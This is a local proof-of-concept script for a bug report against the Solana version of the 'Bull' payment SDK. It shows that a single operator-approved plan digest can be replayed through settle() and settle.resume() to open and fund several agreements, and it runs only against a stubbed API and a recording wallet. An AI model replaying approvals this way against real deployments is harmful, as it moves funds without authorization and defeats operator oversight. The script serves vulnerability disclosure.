// BUG 3 PoC — bull-solana.mjs settle() approvedPlan is NOT one-shot.
// The EVM twin (bull.mjs) burns an approved plan digest in an APPROVED_USED set
// (bull.mjs L502, enforced L1712/L1753). bull-solana.mjs has no equivalent:
// the same approvedPlan digest can execute settle() again and again, and each
// run opens (and funds) a brand-new agreement.
//
// 100% LOCAL: the Bull API is an injected stub `fetch` (settle-plan +
// agreements), the wallet's sendTransaction only RECORDS transactions and
// returns fake signatures. The create transactions the stub "server" returns
// are built with the SDK's OWN exported builder (buildAgreementCreateTx) and
// signed by a throwaway fee signer, so every client-side check the SDK runs
// (verifySteps, quote signature, treasury pin, condition match) genuinely
// passes — exactly as it would against the real server. Fresh throwaway
// ed25519 keys, no funds, no RPC, nothing broadcast.
//
// Run: node bug3-solana-settle.mjs

import { BullSolana, solSignerFromSeed, solWallet, buildAgreementCreateTx, agreementQuoteMessage, messageHash, base58Encode } from "../bull-solana.mjs";
import { randomBytes } from "node:crypto";

// Devnet deployment pins (from the SDK's own SOL_DEVNET_DEPLOYMENT).
const PINS = {
  programIds: {
    escrow: "EfsCz1DkNZ7bpTq7ivgEt7e6pcSuPTsCYxW8b11mJrRD",
    agreement: "FLF8niWfHV2bH8rWieAV2YF5xaTHX4uq2gvik28164FT",
    stream: "3KPSoVWhWeyEqpML6c3CWBvHjxBQytvyetZE6pdxXnch",
  },
  cluster: "devnet",
};
const USDC = "4zMMC9srt5Ri5X14GAgXhaHii3GnPAEERYPJgZJDncDU"; // devnet USDC mint
const TREASURY = "GHyhByM2TzEPMwd3vXzGqiVzNj6DhHTYX4Tc7EpvBXn5";

// Throwaway keys (deterministic seeds, no funds anywhere).
const feeSigner = solSignerFromSeed(new Uint8Array(32).fill(7));
const buyerSigner = solSignerFromSeed(new Uint8Array(32).fill(9));
const seller = solSignerFromSeed(new Uint8Array(32).fill(5)).address;
const arbiter = solSignerFromSeed(new Uint8Array(32).fill(3)).address;
PINS.feeSigner = feeSigner.address;
PINS.treasury = TREASURY;

// Recording wallet: sendTransaction never sends, it records and fakes a signature.
const sentTxs = [];
const wallet = solWallet(buyerSigner, async (tx) => { sentTxs.push(tx); return base58Encode(randomBytes(64)); });

// ---- stubbed Bull API ----
let nonceCounter = 0;
const jsonRes = (j) => ({ ok: true, status: 200, json: async () => j });
const stubFetch = async (url) => {
  const u = String(url);
  if (u.endsWith("/api/v1/settle-plan")) {
    // Deterministic plan: identical on every call, like the real server for identical inputs.
    return jsonRes({ route: "agreement", buyer: buyerSigner.address, seller, amountRaw: "5000000", asset: { mint: USDC }, sends: "nothing", steps: [], policy: { maxUsd: 100, requireDryRun: true } });
  }
  if (u.endsWith("/api/v1/agreements")) {
    // A real server issues a FRESH nonce per quote -> a genuinely distinct agreement each time.
    nonceCounter += 1;
    const now = Math.floor(Date.now() / 1000);
    const q = {
      programId: PINS.programIds.agreement, clusterTag: "devnet",
      payer: buyerSigner.address, payee: seller, mint: USDC, amount: 5000000n,
      expiry: BigInt(now + 72 * 3600), termsHash: "0".repeat(64),
      conditions: [{ kind: 1, party: arbiter, value: 0n, index: 0, k: 0, voters: [] }], // attest by arbiter, as settle() requested
      nonce: BigInt(nonceCounter), feeLamports: 5000n, quoteExpiry: BigInt(now + 600),
    };
    const signature = base58Encode(feeSigner.sign(messageHash(agreementQuoteMessage(q))));
    const tx = buildAgreementCreateTx({ quote: q, signature, feeSigner: feeSigner.address, treasury: TREASURY });
    const txJson = {
      feePayer: tx.feePayer, recentBlockhash: tx.recentBlockhash,
      instructions: tx.instructions.map((ix) => ({ name: ix.name, programId: ix.programId, accounts: ix.accounts, dataBase64: Buffer.from(ix.data).toString("base64") })),
    };
    return jsonRes({ agreementId: `${buyerSigner.address}:${nonceCounter}`, quoteExpiresAt: now + 600, cluster: "devnet", asset: USDC, steps: [{ name: "createAgreement", transaction: txJson }] });
  }
  throw new Error("PoC fetch stub: unexpected URL " + u);
};

const bull = new BullSolana({ baseUrl: "http://127.0.0.1:9/stubbed", fetch: stubFetch, pins: PINS, wallet });
const ARGS = { to: seller, amountUsd: 5, arbiter, policy: { requireDryRun: true, maxUsd: 100 } };

console.log("=== STEP 1: dry-run settle (policy.requireDryRun) ===");
const dry = await bull.settle({ ...ARGS, dryRun: true });
console.log("planDigest (the operator's one approval):", dry.planDigest);
console.log("sends so far:", sentTxs.length, "\n");

console.log("=== STEP 2: execute settle(approvedPlan) — first (legitimate) use ===");
const run1 = await bull.settle({ ...ARGS, approvedPlan: dry.planDigest });
console.log("execution #1 opened agreement:", run1.id, "| sends so far:", sentTxs.length, "\n");

console.log("=== STEP 3: execute settle(approvedPlan) AGAIN with the SAME digest and inputs ===");
try {
  const run2 = await bull.settle({ ...ARGS, approvedPlan: dry.planDigest });
  console.log("execution #2 opened agreement:", run2.id, "| sends so far:", sentTxs.length);
  console.log("\nVERDICT: BUG CONFIRMED — one approvedPlan digest executed TWICE.");
  console.log("Two DISTINCT agreements (" + run1.id + " and " + run2.id + ") were opened and funded");
  console.log("from a single operator approval: the digest is never burned. On the EVM SDK the");
  console.log("second call dies with approval_already_used (APPROVED_USED, bull.mjs L502/L1712).");
  console.log("Recorded sends:", sentTxs.length, "(each is a create_agreement transaction for 5 USDC)");
} catch (e) {
  console.log("execution #2 REFUSED:", e.code || "", e.message, "\n(attack did not reproduce)");
}

// Bonus: the same replay through settle.resume() on two copies of one dry-run state.
console.log("\n=== BONUS: settle.resume() on two copies of the same dry-run state ===");
sentTxs.length = 0;
const dry2 = await bull.settle({ ...ARGS, dryRun: true });
const copyA = JSON.parse(JSON.stringify(dry2.state));
const copyB = JSON.parse(JSON.stringify(dry2.state));
try {
  const ra = await bull.settle.resume(copyA, { approvedPlan: dry2.planDigest });
  const rb = await bull.settle.resume(copyB, { approvedPlan: dry2.planDigest });
  console.log("resume copy A opened:", ra.id, "| resume copy B opened:", rb.id, "| sends:", sentTxs.length);
  console.log("VERDICT: the resume path replays too — #settleResume mutates only the passed copy,");
  console.log("so a second copy of the same snapshot executes the same approval again.");
} catch (e) {
  console.log("resume replay refused:", e.code || "", e.message);
}
